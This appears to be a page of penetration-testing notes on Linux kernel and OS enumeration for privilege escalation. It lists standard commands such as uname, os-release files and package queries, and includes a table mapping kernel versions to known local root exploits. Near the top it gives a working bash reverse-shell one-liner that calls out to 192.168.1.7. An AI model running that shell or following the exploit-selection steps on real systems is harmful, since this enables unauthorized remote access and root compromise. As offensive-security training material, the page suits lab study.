# Linux System & Kernel Enumeration Commands

These commands help gather core operating system and kernel details crucial for environment profiling, privilege escalation, or vulnerability assessment.

## Reverse Shell Example

```bash
bash -c 'exec bash -i &>/dev/tcp/192.168.1.7/443 <&1'
```


## General System Information

- Shows all available system, kernel, and machine information.

```bash
uname -a
```

```bash
Linux my_privilege 3.10.0-1062.18.1.el7.x86_64 #1 SMP Tue Mar 17 23:49:17 UTC 2020 x86_64 x86_64 x86_64 GNU/Linux  
  
Linux  
  
my_privilege				- 	hostname  
  
3.10.0-1062.18.1.el7		-	Kernel Release  
  
x86_64						-	Machine Architecture

```

- Outputs only the kernel release version.

```bash
uname -r
```

- Detailed kernel, version, GCC, and compilation info.

```bash
cat /proc/version
```


## Linux Distribution Details

- Main OS info (ID, version, codename, etc.).

```bash
cat /etc/os-release
```

- CentOS/RHEL release info specifically.

```bash
cat /etc/redhat-release
```

- LSB (Linux Standard Base) release meta information.

```bash
cat /etc/lsb-release
```

- Aggregated release information for most distributions.

```bash
cat /etc/*-release
```

- Shows a distribution info summary.

```bash
lsb_release -a
```


## Advanced System Details

- Kernel and hardware summary, including virtualization.

```bash
hostnamectl
```

- Uptime and system load averages.

```bash
uptime
```

- Displays dmesg output filtered for Linux kernel initialization.

```bash
dmesg | grep -i linux
```

- Shows kernel or boot log lines (if systemd present).

```bash
journalctl | grep -i kernel
```

- List all current kernel parameters.

```bash
sysctl -a
```


## Installed Kernel Packages

- Shows the actively installed kernel version (RPM-based).

```bash
rpm -q kernel
```

- Lists all installed kernel-related packages (RPM-based).

```bash
rpm -qa | grep kernel
```

- Lists all kernel packages on Debian-based systems.

```bash
dpkg -l | grep kernel
```


## Kernel Images \& Boot Files

- Lists all available kernel images within the boot partition.

```bash
ls /boot | grep vmlinuz-
```

These commands collectively enumerate a Linux system’s OS, kernel, package details, distribution, and boot environment, supporting privilege escalation assessments, vulnerability research, and system auditing.

## From kernel version to an exploit

The kernel string is not trivia — it selects your exploit. Feed `uname -r`/`systeminfo` to an automated suggester, then confirm against the module's kernel notes:

```bash
# offline exploit suggestion from the running kernel
./linux-exploit-suggester.sh
# or map the uname string to a CVE by hand
uname -r
```

| Kernel range (approx.) | Candidate exploit |
|------------------------|-------------------|
| 5.8 – 5.16.11 / 5.15.25 / 5.10.102 | [DirtyPipe CVE 2022 0847](DirtyPipe-CVE-2022-0847.md) |
| 5.11 – 6.2 (userns on) | [OverlayFS Privilege Escalation](OverlayFS-Privilege-Escalation.md) (CVE-2023-0386) |
| any with `pkexec` (pre-2022 patch) | [PwnKit (CVE 2021 4034)](PwnKit-(CVE-2021-4034).md) |
| 2.6.22 – 4.8 (pre-patch) | [Kernel Exploitation Using Dirty COW Vulnerability](Kernel-Exploitation-Using-Dirty-COW-Vulnerability.md) |

A host with almost no hotfixes (`rpm -qa | grep kernel` / `dpkg -l | grep linux-image` showing one old build) is a strong signal to reach for a kernel exploit rather than hunting misconfigurations.

### References

- [VulnHub: Escalate My Privileges 1](https://www.vulnhub.com/entry/escalate-my-privileges-1,448/)
- [GTFOBins – Kernel Enumeration](https://gtfobins.github.io/)

## Related
- [Kernel Exploitation Using Dirty COW Vulnerability](Kernel-Exploitation-Using-Dirty-COW-Vulnerability.md) — exploit vulnerable kernel
- [Linux Privilege Escalation Enumeration and Analysis Tools](Linux-Privilege-Escalation-Enumeration-and-Analysis-Tools.md) — automate enumeration
- [Linux User Details](Linux-User-Details.md) — enumerate users and logins
- [Network Interfaces and Configuration Enumeration](Network-Interfaces-and-Configuration-Enumeration.md) — enumerate networking
- [Linux Privilege Escalation](README.md) — parent privesc overview
